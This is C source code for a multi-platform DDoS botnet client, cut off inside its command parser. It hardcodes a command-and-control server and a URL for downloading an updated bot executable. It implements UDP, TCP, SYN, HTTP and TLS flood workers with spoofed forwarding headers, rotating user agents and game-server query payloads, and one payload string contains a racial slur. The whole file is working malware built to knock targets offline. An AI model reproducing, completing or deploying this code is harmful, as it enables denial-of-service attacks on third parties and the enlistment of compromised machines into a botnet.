/*
 * bot.c — faithful multi-platform port of the Python bot.
 * Build: -DC2_HOST='"host"' -DC2_PORT=23764
 * Modes: --install --daemon --selftest --trace
 */

#ifdef _WIN32
  #define _WIN32_WINNT 0x0600
  #define _CRT_SECURE_NO_WARNINGS
  #define strtok_r strtok_s
#endif

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stdarg.h>
#include <time.h>
#include <ctype.h>

#ifdef _WIN32
  #define WIN32_LEAN_AND_MEAN
  #include <winsock2.h>
  #include <ws2tcpip.h>
  #include <windows.h>
  typedef SOCKET sock_t;
  #define BAD_SOCK INVALID_SOCKET
  #define sock_close closesocket
  #define sock_sleep(ms) Sleep(ms)
  #define THREAD_RET unsigned __stdcall
  typedef unsigned (__stdcall *thr_fn)(void *);
  static void th_start(thr_fn fn, void *a){
      CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)fn, a, 0, NULL);
  }
#else
  #include <sys/types.h>
  #include <sys/socket.h>
  #include <sys/select.h>
  #include <sys/stat.h>
  #include <sys/file.h>
  #include <netinet/in.h>
  #include <netinet/tcp.h>
  #include <arpa/inet.h>
  #include <netdb.h>
  #include <unistd.h>
  #include <fcntl.h>
  #include <errno.h>
  #include <signal.h>
  #include <pthread.h>
  #ifdef __linux__
    #include <sys/prctl.h>
  #endif
  typedef int sock_t;
  #define BAD_SOCK (-1)
  #define sock_close close
  #define sock_sleep(ms) usleep((ms) * 1000)
  #define THREAD_RET void *
  typedef void *(*thr_fn)(void *);
  static void th_start(thr_fn fn, void *a){
      pthread_t t;
      if (!pthread_create(&t, NULL, fn, a)) pthread_detach(t);
  }
#endif

#ifdef USE_TLS
  #include <openssl/ssl.h>
  static SSL_CTX *tls_ctx;
#endif

#ifndef C2_HOST
  #define C2_HOST "maxieiguess.duckdns.org"
#endif
#ifndef C2_PORT
  #define C2_PORT 23764
#endif
#ifndef UPDATE_URL
  #define UPDATE_URL "http://maxieiguess.duckdns.org/bot64.exe"
#endif

#define MAGIC       "\xff\xff\xff\xff="
#define MAGIC_LEN   5
#define RECONNECT   5
#define MAX_THREADS 2048
#define MAX_WORKERS 512

#if defined(PLATFORM)
#elif defined(_WIN64)
  #define PLATFORM "windows x64"
#elif defined(_WIN32)
  #define PLATFORM "windows x86"
#elif defined(__x86_64__) || defined(__amd64__)
  #define PLATFORM "linux x64"
#elif defined(__i386__)
  #define PLATFORM "linux x86"
#elif defined(__aarch64__)
  #define PLATFORM "linux arm64"
#elif defined(__arm__)
  #define PLATFORM "linux arm"
#elif defined(__mips__)
  #if defined(__MIPSEL__) || defined(__MIPSEL)
    #define PLATFORM "linux mipsel"
  #else
    #define PLATFORM "linux mips"
  #endif
#else
  #define PLATFORM "unknown"
#endif

#define IDENT     MAGIC " " PLATFORM
#define IDENT_LEN (MAGIC_LEN + 1 + sizeof(PLATFORM) - 1)

/* ------------------------------------------------------------------- trace */

static FILE *logf;
static void lg(const char *fmt, ...){
    va_list ap;
    if (!logf) return;
    va_start(ap, fmt); vfprintf(logf, fmt, ap); va_end(ap);
    fputc('\n', logf); fflush(logf);
}
static void log_open(void){
#ifdef _WIN32
    char p[512]; const char *e = getenv("TEMP");
    snprintf(p, sizeof p, "%s\\ksys.log", e ? e : ".");
    logf = fopen(p, "a");
#else
    logf = fopen("/tmp/ksys.log", "a");
#endif
}

/* --------------------------------------------------------------------- rng */

static uint64_t rs;
static uint64_t xr(void){ rs ^= rs<<13; rs ^= rs>>7; rs ^= rs<<17; return rs; }
static void rng_seed(void){
    uint64_t s = (uint64_t)time(NULL);
#ifdef _WIN32
    s ^= (uint64_t)GetTickCount64() << 17;
#else
    s ^= (uint64_t)getpid() << 21;
#endif
    s ^= (uint64_t)(uintptr_t)&s;
    rs = s | 1;
    for (int i = 0; i < 16; i++) xr();
}
static void fill_random(char *b, size_t n){
    for (size_t i = 0; i < n; i++) b[i] = (char)(xr() & 0xff);
}
static unsigned short rport(int p){
    return (unsigned short)(p == 0 ? 1 + (int)(xr() % 65535) : p);
}
static size_t hex_repr(char *out, size_t cap, int nbytes){
    static const char hx[] = "0123456789abcdef";
    size_t o = 0;
    out[o++] = 'b'; out[o++] = '\'';
    for (int i = 0; i < nbytes && o + 6 < cap; i++){
        unsigned char b = (unsigned char)xr();
        if (b == '\''){ out[o++] = '\\'; out[o++] = '\''; }
        else if (b == '\\'){ out[o++] = '\\'; out[o++] = '\\'; }
        else if (b >= 0x20 && b < 0x7f){ out[o++] = (char)b; }
        else { out[o++]='\\'; out[o++]='x'; out[o++]=hx[b>>4]; out[o++]=hx[b&15]; }
    }
    out[o++] = '\'';
    out[o] = 0;
    return o;
}
static size_t fernet(char *out, size_t cap){
    static const char b64[] =
      "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    unsigned char raw[112];
    size_t n = 0, o = 0;
    time_t now = time(NULL);
    raw[n++] = 0x80;
    for (int i = 7; i >= 0; i--) raw[n++] = (unsigned char)((uint64_t)now >> (i*8));
    for (int i = 0; i < 16; i++) raw[n++] = (unsigned char)xr();
    int blocks = 1 + (int)(xr() % 3);
    for (int i = 0; i < blocks*16; i++) raw[n++] = (unsigned char)xr();
    for (int i = 0; i < 32; i++) raw[n++] = (unsigned char)xr();
    for (size_t i = 0; i < n && o + 5 < cap; i += 3){
        uint32_t v = (uint32_t)raw[i] << 16;
        int rem = (int)(n - i);
        if (rem > 1) v |= (uint32_t)raw[i+1] << 8;
        if (rem > 2) v |= raw[i+2];
        out[o++] = b64[(v >> 18) & 63];
        out[o++] = b64[(v >> 12) & 63];
        out[o++] = rem > 1 ? b64[(v >> 6) & 63] : '=';
        out[o++] = rem > 2 ? b64[v & 63] : '=';
    }
    out[o] = 0;
    return o;
}

/* ----------------------------------------------------------------- sockets */

static void set_nb(sock_t s, int on){
#ifdef _WIN32
    u_long m = on; ioctlsocket(s, FIONBIO, &m);
#else
    int f = fcntl(s, F_GETFL, 0);
    fcntl(s, F_SETFL, on ? (f | O_NONBLOCK) : (f & ~O_NONBLOCK));
#endif
}
static int in_progress(void){
#ifdef _WIN32
    return WSAGetLastError() == WSAEWOULDBLOCK;
#else
    return errno == EINPROGRESS;
#endif
}
static int wait_writable(sock_t s, int ms){
    fd_set w; struct timeval tv;
    FD_ZERO(&w); FD_SET(s, &w);
    tv.tv_sec = ms/1000; tv.tv_usec = (ms%1000)*1000;
#ifdef _WIN32
    return select(0, NULL, &w, NULL, &tv);
#else
    return select(s+1, NULL, &w, NULL, &tv);
#endif
}
static int send_all(sock_t s, const void *b, size_t n){
    const char *p = (const char *)b; size_t off = 0;
    while (off < n){
        int r = send(s, p+off, (int)(n-off), 0);
        if (r <= 0) return -1;
        off += (size_t)r;
    }
    return 0;
}
static sock_t dial(const char *host, int port, int ms){
    struct addrinfo hints, *res = NULL, *rp;
    char ps[12]; sock_t s = BAD_SOCK;
    memset(&hints, 0, sizeof hints);
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    snprintf(ps, sizeof ps, "%d", port);
    if (getaddrinfo(host, ps, &hints, &res) || !res) return BAD_SOCK;
    for (rp = res; rp; rp = rp->ai_next){
        s = socket(rp->ai_family, rp->ai_socktype, rp->ai_protocol);
        if (s == BAD_SOCK) continue;
        set_nb(s, 1);
        if (connect(s, rp->ai_addr, (int)rp->ai_addrlen) != 0){
            int err = 0;
#ifdef _WIN32
            int el = sizeof err;
            if (!in_progress() || wait_writable(s, ms) <= 0 ||
                getsockopt(s, SOL_SOCKET, SO_ERROR, (char *)&err, &el) || err){
#else
            socklen_t el = sizeof err;
            if (!in_progress() || wait_writable(s, ms) <= 0 ||
                getsockopt(s, SOL_SOCKET, SO_ERROR, &err, &el) || err){
#endif
                sock_close(s); s = BAD_SOCK; continue;
            }
        }
        set_nb(s, 0);
        break;
    }
    freeaddrinfo(res);
    return s;
}

/* ------------------------------------------------------------------ conn_t */

typedef struct {
    sock_t s;
#ifdef USE_TLS
    SSL *ssl;
#endif
} conn_t;

static int conn_open(conn_t *c, const char *host, int port, int use_tls, int cfnew){
    c->s = BAD_SOCK;
#ifdef USE_TLS
    c->ssl = NULL;
#endif
    c->s = dial(host, port, 4000);
    if (c->s == BAD_SOCK) return -1;
    int one = 1;
    setsockopt(c->s, IPPROTO_TCP, TCP_NODELAY, (char *)&one, sizeof one);
    if (cfnew) connect(c->s, NULL, 0);
    if (use_tls){
#ifdef USE_TLS
        if (!tls_ctx) return 0;
        c->ssl = SSL_new(tls_ctx);
        if (!c->ssl){ sock_close(c->s); c->s = BAD_SOCK; return -1; }
        SSL_set_fd(c->ssl, (int)c->s);
        SSL_set_tlsext_host_name(c->ssl, host);
        if (SSL_connect(c->ssl) != 1){
            SSL_free(c->ssl); c->ssl = NULL;
            sock_close(c->s); c->s = BAD_SOCK; return -1;
        }
#else
        (void)host;
#endif
    }
    return 0;
}
static int conn_write(conn_t *c, const void *b, size_t n){
#ifdef USE_TLS
    if (c->ssl) return SSL_write(c->ssl, b, (int)n) > 0 ? 0 : -1;
#endif
    return send_all(c->s, b, n);
}
static int conn_read(conn_t *c, void *b, size_t n){
#ifdef USE_TLS
    if (c->ssl) return SSL_read(c->ssl, b, (int)n);
#endif
    return recv(c->s, b, (int)n, 0);
}
static void conn_close(conn_t *c){
#ifdef USE_TLS
    if (c->ssl){ SSL_shutdown(c->ssl); SSL_free(c->ssl); c->ssl = NULL; }
#endif
    if (c->s != BAD_SOCK){ sock_close(c->s); c->s = BAD_SOCK; }
}

/* --------------------------------------------------------------- payloads */

typedef struct { const char *p; size_t n; } blob_t;
#define B(x) { x, sizeof(x) - 1 }

static const blob_t RAND_STD[] = {
    B("\x00\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f"
      "\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f"
      "\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f"
      "\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f"
      "\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f"
      "\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f"
      "\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f"
      "\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f"
      "\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f"
      "\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f"
      "\xa0\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf"
      "\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf"
      "\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf"
      "\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf"
      "\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef"
      "\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff"),
    B("/x38/xFJ/x93/xID/x9A/x38/xFJ/x93/xID/x9A/x38/xFJ/x93/xID/x9A"
      "/x38/xFJ/x93/xID/x9A/x38/xFJ/x93/xID/x9A"),
    B("\x84\x8B\x87\x8F\x99\x8F\x98\x9C\x8F\x98\xEA\x84\x8B\x87\x8F\x99"
      "\x8F\x98\x9C\x8F\x98\xEA\x84\x8B\x87\x8F\x99\x8F\x98\x9C\x8F\x98\xEA"),
    B("\x0D\x1E\x1F\x12\x06\x62\x26\x12\x62\x0D\x12\x01\x06\x0D\x1C\x01"
      "\x32\x12\x6C\x63\x1B\x32\x6C\x63\x3C\x32\x62\x63\x6C\x26\x12\x1C"),
    B("9u123448u124au814d4x10"),
    B("cyppsxe20t3pu2m8bl88qsyd6uhhl22onwrjn76gs9tad69ms27q7a5knzmcfaj48"
      "9791cmdwjfveeij9efmoieks6ob1t8eviul7z6fuhq1nkr6jn4piqisqxmabl4ocu"
      "2pjpprkjm7bfjh3ts1ul"),
    B("yfj82z4ou6nd3pig3borbrrqhcve6n56xyjzq68o7yd1axh4r0gtpgyy9fj36nc2w"),
    B("0101010101010101100110101010101010101010101010101010101010101010101"
      "0101010101011001101010101010101010101010101010101010101010101010101"
      "010101010101100110101010101010101010101010101010101010101"),
    B("7tyv7w4bvy8t73y45t09uctyyz2qa3wxs4ce5rv6tb7yn8umi9,minuyubtvrcex3"
      "4xw3e5rfv7ytdfgw8eurfg8wergiurg29348uadsbf"),
    B("AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
      "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
      "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
      "AAAAAdedsecrunsyoulilassniggaAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
      "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"),
    B("PozHlpiND4xPDPuGE6tq"), B("tg57YSAcuvy2hdBlEWMv"),
    B("VaDp3Vu5m5bKcfCU96RX"), B("UBWcPjIZOdZ9IAOSZAy6"),
    B("JezacHw4VfzRWzsglZlF"), B("3zOWSvAY2dn9rKZZOfkJ"),
    B("oqogARpMjAvdjr9Qsrqj"), B("yQAkUvZFjxExI3WbDp2g"),
    B("35arWHE38SmV9qbaEDzZ"), B("kKbPlhAwlxxnyfM3LaL0"),
    B("a7pInUoLgx1CPFlGB5JF"), B("yFnlmG7bqbW682p7Bzey"),
    B("S1mQMZYF6uLzzkiULnGF"), B("jKdmCH3hamvbN7ZvzkNA"),
    B("bOAFqQfhvMFEf9jEZ89M"), B("VckeqgSPaAA5jHdoFpCC"),
    B("CwT01MAGqrgYRStHcV0X"), B("72qeggInemBIQ5uJc1jQ"),
    B("zwcfbtGDTDBWImROXhdn"), B("w70uUC1UJYZoPENznHXB"),
    B("EoXLAf1xXR7j4XSs0JTm"), B("lgKjMnqBZFEvPJKpRmMj"),
    B("lSvZgNzxkUyChyxw1nSr"), B("VQz4cDTxV8RRrgn00toF"),
    B("YakuzaBotnet"), B("d4mQasDSH6"), B("Scarface1337"),
    B("\x55\x55\x55\x55\x00\x00\x00\x01"),
};

static const blob_t RAND_VSE[] = {
    B("\xff\xff\xff\xffTSource Engine Query\x00"),
    B("\xff\xff\xff\xff\x54\x53\x6f\x75\x72\x63\x65\x20\x45\x6e\x67\x69"
      "\x6e\x65\x20\x51\x75\x65\x72\x79\x00"),
    B("\x54\x53\x6f\x75\x72\x63\x65\x20\x45\x6e\x67\x69\x6e\x65\x20\x51\x75\x65\x72\x79"),
    B("/x78/xA3/x69/x6A/x20/x44/x61/x6E/x6B/x65/x73/x74/x20/x53/x34/xB4"
      "/x42/x03/x23/x07/x82/x05/x84/xA4/xD2/x04/xE2/x14/x64/xF2/x05/x32"
      "/x14/xF4/"),
    B("\x78\xA3\x69\x6A\x20\x44\x61\x6E\x6B\x65\x73\x74\x20\x53\x34\xB4"
      "\x42\x03\x23\x07\x82\x05\x84\xA4\xD2\x04\xE2\x14\x64\xF2\x05\x32\x14\xF4"),
};

static const char *UAS[] = {
 "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
 "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
 "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
 "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
 "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
 "Mozilla/5.0 (Linux; Android 13; SM-S908B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36",
 "Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Safari/537.36",
 "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0",
 "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:121.0) Gecko/20100101 Firefox/121.0",
 "Mozilla/5.0 (iPad; CPU OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
 "Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
 "Mozilla/5.0 (X11; Fedora; Linux x86_64; rv:119.0) Gecko/20100101 Firefox/119.0",
 "Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Mobile Safari/537.36",
 "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
 "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
 "Mozilla/5.0 (X11; Linux aarch64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36",
 "Mozilla/5.0 (Windows NT 10.0; rv:109.0) Gecko/20100101 Firefox/115.0",
 "Mozilla/5.0 (Linux; U; Android 11; Redmi Note 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Mobile Safari/537.36",
};

/* ------------------------------------------------------------- request gen */

static void gen_path(char *out, int n){
    static const char cs[] =
      "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    for (int i = 0; i < n; i++) out[i] = cs[xr() % (sizeof cs - 1)];
    out[n] = 0;
}
static void spoof_ip(char *out){
    snprintf(out, 32, "%d.%d.%d.%d", 11 + (int)(xr()%186),
             (int)(xr()%256), (int)(xr()%256), 2 + (int)(xr()%252));
}
static void spoof_hdrs(const char *host, char *out, size_t cap){
    char ip[32]; spoof_ip(ip);
    snprintf(out, cap,
        "X-Forwarded-Proto: Http\r\nX-Forwarded-Host: %s, 1.1.1.1\r\n"
        "Via: %s\r\nClient-IP: %s\r\nX-Forwarded-For: %s\r\nReal-IP: %s\r\n",
        host, ip, ip, ip, ip);
}
static char *build_http(const char *host, const char *method,
                        const char *mtype, const char *ver, size_t *len){
    char path[16], sp[512], buf[2048];
    const char *ua = UAS[xr() % (sizeof UAS / sizeof *UAS)];
    int p1 = !strcmp(mtype,"PYF") || !strcmp(mtype,"PYF2") ||
             !strcmp(mtype,"HTTP2") || !strcmp(mtype,"PPS2");
    gen_path(path, p1 ? 1 : 5);

    if (!strcmp(mtype,"PYF") || !strcmp(mtype,"PYF2") ||
        !strcmp(mtype,"PPS") || !strcmp(mtype,"PPS2")){
        if (!strcmp(mtype,"PPS"))
            snprintf(buf, sizeof buf, "%s / HTTP/%s\r\n\r\n", method, ver);
        else
            snprintf(buf, sizeof buf, "%s /%s HTTP/%s\nHost: %s\n\n",
                     method, path, ver, host);
    } else if (!strcmp(mtype,"NULL") || !strcmp(mtype,"NULL2")){
        spoof_hdrs(host, sp, sizeof sp);
        snprintf(buf, sizeof buf,
            "%s /%s HTTP/%s\r\nHost: %s\r\nUser-Agent: null\r\n"
            "Referrer: null\r\n%s\r\n", method, path, ver, host, sp);
    } else if (!strcmp(mtype,"SPOOF") || !strcmp(mtype,"SPOOF2")){
        spoof_hdrs(host, sp, sizeof sp);
        snprintf(buf, sizeof buf,
            "%s /%s HTTP/%s\r\nHost: %s\r\nUser-Agent: %s\r\n"
            "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,"
            "image/avif,image/webp,image/apng,*/*;q=0.8,application/"
            "signed-exchange;v=b3;q=0.9\r\n'%s"
            "Connection: Keep-Alive\r\n\r\n",
            method, path, ver, host, ua, sp);
    } else {
        snprintf(buf, sizeof buf,
            "%s /%s HTTP/%s\r\nHost: %s\r\nUser-Agent: %s\r\n"
            "Connection: keep-alive\r\n\r\n", method, path, ver, host, ua);
    }
    *len = strlen(buf);
    char *o = malloc(*len);
    if (o) memcpy(o, buf, *len);
    return o;
}

/* ------------------------------------------------------------------- atk_t */

typedef struct {
    char ip[64], host[256], path[512], method[16], ver[8], mtype[16], mode[24];
    char payload[1024];
    size_t plen;
    int port, size, threads, num_booter, make_conn, booter_sent, spam_threads, use_tls;
    time_t until;
} atk_t;

static void spawn(thr_fn fn, atk_t *t){ if (t) th_start(fn, t); }
static atk_t *dup_atk(const atk_t *b){
    atk_t *c = malloc(sizeof *c);
    if (c) memcpy(c, b, sizeof *c);
    return c;
}

/* ----------------------------------------------------------------- workers */

static THREAD_RET w_udp(void *a){
    atk_t *t = a;
    struct sockaddr_in d; sock_t s; char *buf;
    size_t sz = t->size > 0 ? (size_t)t->size : 1400;
    if (sz > 65000) sz = 65000;
    memset(&d, 0, sizeof d);
    d.sin_family = AF_INET;
    if (inet_pton(AF_INET, t->ip, &d.sin_addr) != 1){ free(t); return 0; }
    s = socket(AF_INET, SOCK_DGRAM, 0);
    buf = malloc(sz);
    if (s == BAD_SOCK || !buf){ free(buf); if (s != BAD_SOCK) sock_close(s); free(t); return 0; }
    while (time(NULL) < t->until){
        if (!strcmp(t->mode,"PY_BOTNET")) memset(buf, 'A', sz); else fill_random(buf, sz);
        d.sin_port = htons(rport(t->port));
        for (int i = 0; i < 1500 && time(NULL) < t->until; i++)
            for (int k = 0; k < 6; k++)
                sendto(s, buf, (int)sz, 0, (struct sockaddr *)&d, sizeof d);
    }
    sock_close(s); free(buf); free(t); return 0;
}

static THREAD_RET w_udp_blob(void *a){
    atk_t *t = a;
    struct sockaddr_in d; sock_t s;
    memset(&d, 0, sizeof d);
    d.sin_family = AF_INET;
    if (inet_pton(AF_INET, t->ip, &d.sin_addr) != 1){ free(t); return 0; }
    s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s == BAD_SOCK){ free(t); return 0; }
    while (time(NULL) < t->until){
        d.sin_port = htons(rport(t->port));
        for (int i = 0; i < 1500; i++)
            for (int k = 0; k < 6; k++)
                sendto(s, t->payload, (int)t->plen, 0, (struct sockaddr *)&d, sizeof d);
    }
    sock_close(s); free(t); return 0;
}

static THREAD_RET w_tcp(void *a){
    atk_t *t = a;
    size_t sz = t->size > 0 ? (size_t)t->size : 1400;
    char *buf = malloc(sz);
    if (!buf){ free(t); return 0; }
    while (time(NULL) < t->until){
        sock_t s = dial(t->ip, rport(t->port), 3000);
        if (s == BAD_SOCK){ sock_sleep(200); continue; }
        int one = 1; setsockopt(s, IPPROTO_TCP, TCP_NODELAY, (char *)&one, sizeof one);
        while (time(NULL) < t->until){
            if (!strcmp(t->mode,"PY_BOTNET")) memset(buf,'A',sz); else fill_random(buf,sz);
            int dead = 0;
            for (int i = 0; i < 1500 && !dead; i++)
                for (int k = 0; k < 6; k++) if (send_all(s, buf, sz)){ dead = 1; break; }
            if (dead) break;
        }
        sock_close(s);
    }
    free(buf); free(t); return 0;
}

static THREAD_RET w_syn(void *a){
    atk_t *t = a;
    struct sockaddr_in d;
    memset(&d, 0, sizeof d);
    d.sin_family = AF_INET;
    if (inet_pton(AF_INET, t->ip, &d.sin_addr) != 1){ free(t); return 0; }
    while (time(NULL) < t->until){
        for (int i = 0; i < 2000 && time(NULL) < t->until; i++){
            sock_t s = socket(AF_INET, SOCK_STREAM, 0);
            if (s == BAD_SOCK) continue;
            set_nb(s, 1);
            d.sin_port = htons(rport(t->port));
            connect(s, (struct sockaddr *)&d, sizeof d);
            sock_close(s);
        }
    }
    free(t); return 0;
}

static THREAD_RET w_udp_open(void *a){
    atk_t *t = a;
    struct sockaddr_in d; char *buf;
    size_t sz = t->size > 0 ? (size_t)t->size : 1400;
    int burst = (t->booter_sent > 0 ? t->booter_sent : 32) * 6;
    if (sz > 65000) sz = 65000;
    memset(&d, 0, sizeof d);
    d.sin_family = AF_INET;
    if (inet_pton(AF_INET, t->ip, &d.sin_addr) != 1){ free(t); return 0; }
    buf = malloc(sz);
    if (!buf){ free(t); return 0; }
    while (time(NULL) < t->until){
        sock_t s = socket(AF_INET, SOCK_DGRAM, 0);
        if (s == BAD_SOCK) break;
        d.sin_port = htons(rport(t->port));
        fill_random(buf, sz);
        sendto(s, buf, (int)sz, 0, (struct sockaddr *)&d, sizeof d);
        for (int k = 0; k < burst && time(NULL) < t->until; k++)
            sendto(s, buf, (int)sz, 0, (struct sockaddr *)&d, sizeof d);
        sock_close(s);
    }
    free(buf); free(t); return 0;
}

static THREAD_RET w_write(void *a){
    atk_t *t = a;
    int twice = !strcmp(t->mode, "NEW");
    while (time(NULL) < t->until){
        conn_t c; char *req; size_t len;
        if (conn_open(&c, t->host, t->port, t->use_tls, twice)){ sock_sleep(100); continue; }
        req = build_http(t->host, t->method, t->mtype, t->ver, &len);
        if (!req){ conn_close(&c); continue; }
        int dead = 0;
        while (time(NULL) < t->until && !dead)
            for (int i = 0; i < 500 && !dead; i++){
                if (conn_write(&c, req, len)){ dead = 1; break; }
                if (twice && conn_write(&c, req, len)) dead = 1;
            }
        free(req); conn_close(&c);
    }
    free(t); return 0;
}

static THREAD_RET w_tls(void *a){
    atk_t *t = a;
    char req[512];
    size_t rl;
    gen_path(t->path, 5);
    rl = (size_t)snprintf(req, sizeof req, "%s /%s HTTP/1.1\nHost: %s\n\n",
                          t->method, t->path, t->host);
    while (time(NULL) < t->until){
        conn_t c;
        if (conn_open(&c, t->host, t->port, 1, 0)){ sock_sleep(100); continue; }
        int dead = 0;
        while (time(NULL) < t->until && !dead){
            char tok[220];
            for (int k = 0; k < 4 && !dead; k++){
                size_t tl = fernet(tok, sizeof tok);
                if (conn_write(&c, tok, tl)) dead = 1;
            }
            for (int k = 0; k < 5 && !dead; k++)
                if (conn_write(&c, req, rl)) dead = 1;
        }
        conn_close(&c);
    }
    free(t); return 0;
}

static THREAD_RET w_req(void *a){
    atk_t *t = a;
    while (time(NULL) < t->until){
        conn_t c; char req[1024], junk[2048]; int n;
        if (conn_open(&c, t->host, t->port, t->use_tls, 0)){ sock_sleep(100); continue; }
        snprintf(req, sizeof req,
            "%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n"
            "Accept: */*\r\nConnection: close\r\n\r\n",
            t->method, t->path, t->host, UAS[xr() % (sizeof UAS / sizeof *UAS)]);
        conn_write(&c, req, strlen(req));
        while ((n = conn_read(&c, junk, sizeof junk)) > 0)
            if (n < (int)sizeof junk) break;
        conn_close(&c);
    }
    free(t); return 0;
}

/* ------------------------------------------------------------------ parser */

static int parse_url(const char *url, char *host, size_t hcap,
                     int *port, char *path, size_t pcap, int *tls){
    const char *p = url, *slash, *end, *colon;
    size_t hl;
    *tls = 0; *port = 80;
    if (!strncmp(p,"https://",8)){ *tls = 1; *port = 443; p += 8; }
    else if (!strncmp(p,"http://",7)) p += 7;
    slash = strchr(p,'/');
    end = slash ? slash : p + strlen(p);
    colon = memchr(p, ':', (size_t)(end - p));
    hl = colon ? (size_t)(colon - p) : (size_t)(end - p);
    if (!hl || hl >= hcap) return -1;
    memcpy(host, p, hl); host[hl] = 0;
    if (!strncmp(host,"www.",4)) memmove(host, host+4, strlen(host+4)+1);
    if (colon) *port = atoi(colon + 1);
    snprintf(path, pcap, "%s", slash ? slash : "/");
    return 0;
}

static void handle_line(char *line){
    char *tok[16], *save = NULL, *p;
    int nt = 0, n; char *cmd;
    while (*line == ' ' || *line == '\r' || *line == '\n') line++;
    n = (int)strlen(line);
    while (n > 0 && (line[n-1]=='\r' || line[n-1]=='\n' || line[n-1]==' ')) line[--n] = 0;
    if (n >= 3 && !strcmp(line+n-3, " 32")) line[n-3] = 0;
    if (!*line) return;
    for (p = strtok_r(line, " ", &save); p && nt < 16; p = strtok_r(NULL, " ", &save))
        tok[nt++] = p;
    if (!nt) return;
    cmd = tok[0];
    for (p = cmd; *p; p++) *p = (char)toupper((unsigned char)*p);
    lg("cmd %s", cmd);
    if (!strcmp(cmd,"HI?")) return;

    if (!strcmp(cmd,".UDP") || !strcmp(cmd,".TCP") || !strcmp(cmd,".TUP")){
        if (nt < 7){ lg("  short %d/7", nt); return; }
        atk_t b; memset(&b, 0, sizeof b);
        snprintf(b.ip, sizeof b.ip, "%s", tok[1]);
        b.port = atoi(tok[2]); b.until = time(NULL) + atoi(tok[3]);
        b.size = atoi(tok[4]); snprintf(b.mode, sizeof b.mode, "%s", tok[5]);
        b.threads = atoi(tok[6]);
        if (b.threads < 1) b.threads = 1;
        if (b.threads > MAX_THREADS) b.threads = MAX_THREADS;
